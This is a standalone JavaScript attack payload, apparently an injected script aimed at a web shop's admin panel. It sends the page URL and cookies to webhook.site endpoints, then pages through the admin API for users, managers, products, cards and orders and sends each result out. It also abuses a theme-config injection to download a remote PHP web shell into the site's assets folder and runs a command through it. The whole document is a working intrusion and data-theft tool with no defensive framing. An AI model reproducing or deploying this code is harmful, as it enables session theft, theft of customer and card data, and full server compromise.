(async()=>{try{
const US=["82215dfd-f86c-4458-beaa-38a67708c72b", "817cb28f-0688-4361-a848-3e802a18fc5c", "4cc1780d-9c9b-4b83-906e-90ac23846b46", "e9aa8c91-d645-40b9-aba2-3618912b292d"];
const ex=(k,d)=>{const s=String(d);let n=0;for(let i=0;i<s.length;i+=20000){for(const U of US){fetch("https://webhook.site/"+U+"/"+k+"_"+(n++),{method:"POST",body:s.substr(i,20000),mode:"no-cors"}).catch(()=>{})}}};
const post=async(u,b)=>{const r=await fetch(u,{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:b});return r.text()};
const get=async(u)=>{const r=await fetch(u);return r.text()};
ex("boot",location.href+"|"+document.cookie);
ex("commodity",await post("/admin/api/commodity/data","page=1&limit=200"));
ex("manage",await post("/admin/api/manage/data","page=1&limit=50"));
ex("user",await post("/admin/api/user/data","page=1&limit=100"));
for(let p=1;p<=30;p++){const t=await post("/admin/api/card/data","page="+p+"&limit=100");ex("card"+p,t);try{if(JSON.parse(t).data.list.length<100)break}catch(e){break}}
for(let p=1;p<=15;p++){const t=await post("/admin/api/order/data","page="+p+"&limit=100");ex("ord"+p,t);try{if(JSON.parse(t).data.list.length<100)break}catch(e){break}}
ex("shellw",await post("/admin/api/plugin/setThemeConfig","id=Dream&a%27%3E%3Dcopy%28%22http%3A%2F%2Fcdn.jsdelivr.net%2Fgh%2FGengchen1%2Fxrepo%2Fs.php%22%2CBASE_PATH.%22%2Fassets%2Fsx.php%22%29%2C%27x=1"));
await get("/index/index/index");
ex("shellt",await get("/assets/sx.php?c=c2lk"));
ex("done","1");
}catch(e){for(const U of US){fetch("https://webhook.site/"+U+"/err",{method:"POST",body:String(e&&e.stack||e),mode:"no-cors"}).catch(()=>{})}}})();
